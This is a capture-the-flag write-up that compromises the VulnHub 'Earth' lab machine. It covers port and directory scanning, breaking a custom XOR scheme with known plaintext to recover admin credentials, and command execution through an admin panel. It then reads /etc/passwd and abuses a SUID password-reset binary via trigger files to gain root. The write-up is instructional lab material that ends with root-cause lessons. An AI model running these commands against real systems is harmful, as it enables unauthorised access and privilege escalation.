VulnHub: The Planets — Earth
Write-up

Target: 192.168.56.107 (earth.local / terratest.earth.local)
Difficulty: Easy–Medium
Flags: user & root

1. Recon
Host discovery
bash
nmap -sn 192.168.56.0/24

Found the target at 192.168.56.107.

Port scan
bash
nmap -sV -sC -n 192.168.56.107
Port	Service	Version
22	SSH	OpenSSH 8.6
80	HTTP	Apache 2.4.51 (Fedora), mod_wsgi, Python 3.9
443	HTTPS	Same stack, valid cert

The SSL certificate's Subject Alternative Name revealed two virtual hosts:

DNS:earth.local, DNS:terratest.earth.local

This explained the 400 Bad Request when browsing the bare IP — the server routes by Host header, not by IP.

Setting up name resolution

Added both names to /etc/hosts:

192.168.56.107  earth.local
192.168.56.107  terratest.earth.local
2. Web Enumeration

Browsing http://earth.local and http://terratest.earth.local both served an "Earth Secure Messaging Service" Django app — a form to submit a message + a "message key", with a list of previously submitted (XOR-encrypted, hex-encoded) messages below.

Directory brute-forcing
bash
gobuster dir -u http://earth.local -w /usr/share/wordlists/dirb/common.txt -x php,py,txt,bak
gobuster dir -u http://terratest.earth.local -w /usr/share/wordlists/dirb/common.txt -x php,py,txt,bak

Both vhosts exposed /admin (301 redirect) and a 403'd /cgi-bin/.

robots.txt

robots.txt only existed on HTTPS terratest.earth.local:

bash
curl -k https://terratest.earth.local/robots.txt

It disallowed indexing of many extensions, including a very specific entry:

Disallow: /testingnotes.*
testingnotes.txt
bash
curl -k https://terratest.earth.local/testingnotes.txt

Contents (paraphrased):

The messaging system uses XOR encryption.
testdata.txt was used to test the encryption.
Admin portal username is terra.
testdata.txt
bash
curl -k https://terratest.earth.local/testdata.txt

Returned a plaintext paragraph about Earth's formation — 403 bytes long.

3. Breaking the XOR Encryption

One of the three "Previous Messages" on the homepage was also exactly 403 bytes (hex-decoded), matching testdata.txt in length — strongly suggesting it was the encrypted form of that same file.

Known-plaintext attack

Since plaintext XOR ciphertext = keystream, XOR-ing the known plaintext against that ciphertext recovered a cleanly repeating keystream:

python
plaintext = open('testdata.txt','rb').read()
ciphertext = bytes.fromhex(msg3_hex)
keystream = bytes([p ^ c for p, c in zip(plaintext, ciphertext)])

The keystream repeated every 28 bytes, revealing the key:

earthclimatechangebad4humans
Confirming how encryption works

To understand the scheme fully, a message was submitted through the form itself:

Message: AAAAAAAAAAAAAAAAAAAA
Message key: test

The resulting ciphertext decrypted (plaintext XOR ciphertext) to testtesttest... — confirming that the user-supplied message_key field is used directly as the XOR key for that specific message. This explained why the master key only decrypted the one message it was tied to, and not the others.

4. Initial Access

With a username (terra) and a password candidate (the recovered key), logging into the admin panel succeeded:

URL: https://earth.local/admin
Username: terra
Password: earthclimatechangebad4humans

This exposed an "Admin Command Tool" — a web page that runs arbitrary CLI commands on the server (effectively a built-in RCE), running as the apache user:

id
→ uid=48(apache) gid=48(apache) groups=48(apache)

Limitations of this shell:

Each command runs in its own isolated process (no persistent session — cd doesn't persist).
Outbound network connections are explicitly blocked ("Remote connections are forbidden"), ruling out a straightforward reverse shell.
5. Privilege Escalation
Enumeration via the command tool
bash
cat /etc/passwd          # revealed a real user: earth (uid 1000, /bin/bash)
find / -user earth 2>/dev/null   # /home/earth, /var/spool/mail/earth (both permission-denied to apache)
find / -iname "settings.py" 2>/dev/null   # /var/earth_web/earth_web/settings.py
sudo -l                  # requires a password/terminal — dead end
find / -perm -4000 -type f 2>/dev/null   # SUID binaries

The SUID list contained one binary that doesn't belong to a standard Linux install:

/usr/sbin/reset_root   (-rwsr-xr-x, owned by root)
Analyzing reset_root
bash
file /usr/sbin/reset_root
/usr/sbin/reset_root        # ran directly

Output:

CHECKING IF RESET TRIGGERS PRESENT...
RESET FAILED, ALL TRIGGERS ARE NOT PRESENT.

Extracting strings from the binary:

bash
strings /usr/bin/reset_root

revealed the full logic path:

RESET TRIGGERS ARE PRESENT, RESETTING ROOT PASSWORD TO: Earth
/usr/bin/echo 'root:Earth' | /usr/sbin/chpasswd

So the binary checks for the existence of specific files (its "triggers") before resetting root's password. The three required files are:

/dev/shm/kHgTFI5G
/dev/shm/Zw7bV9U5
/tmp/kcM0Wewe

Because /dev/shm and /tmp are world-writable, the low-privileged apache user can create them:

bash
touch /dev/shm/kHgTFI5G /dev/shm/Zw7bV9U5 /tmp/kcM0Wewe
/usr/bin/reset_root

Output:

RESET TRIGGERS ARE PRESENT, RESETTING ROOT PASSWORD TO: Earth

Root's password is now Earth.

6. Getting Root

Direct ssh root@192.168.56.107 failed despite the correct password — PermitRootLogin is disabled over SSH. Instead, su was used directly through the Admin Command Tool:

bash
echo 'Earth' | su root -c 'cat /root/root_flag.txt'

This returned the root flag along with a congratulatory banner from the box's author:

Congratulations on completing Earth!
root_flag_b0da9554d29db2117b02aa8b66ec492e
7. Summary of Attack Path
Recon — nmap scan found SSH/HTTP/HTTPS; SSL cert SANs revealed two virtual hosts.
Web enumeration — vhost-aware directory brute-forcing found /admin; robots.txt (HTTPS-only, terratest vhost) leaked testingnotes.txt.
Crypto weakness — testingnotes.txt described a custom XOR "secure messaging" scheme; a known-plaintext attack against testdata.txt recovered the key used for one stored message, and testing the message form confirmed the message_key parameter doubles as the raw XOR key.
Initial access — recovered admin credentials (terra / recovered key) granted access to an "Admin Command Tool" with command execution as apache.
Privilege escalation — a non-standard SUID binary (reset_root) reset root's password once three attacker-creatable trigger files existed in world-writable directories.
Root — su (SSH root login was disabled) using the reset password retrieved the root flag.
Key Takeaways / Root Causes
Virtual-host-based secrets: sensitive files (robots.txt, testingnotes.txt) were only reachable via a specific Host header + HTTPS, demonstrating the value of thorough vhost enumeration.
Home-grown cryptography: a custom XOR "encryption" scheme with a user-controllable key is trivially broken via known-plaintext analysis.
Dangerous admin tooling: an authenticated "run any CLI command" admin feature is effectively RCE by design.
Insecure SUID binary: reset_root trusted the mere existence of files in world-writable locations (/tmp, /dev/shm) as an authorization check — a classic insecure design pattern allowing any local user to trigger a privileged action.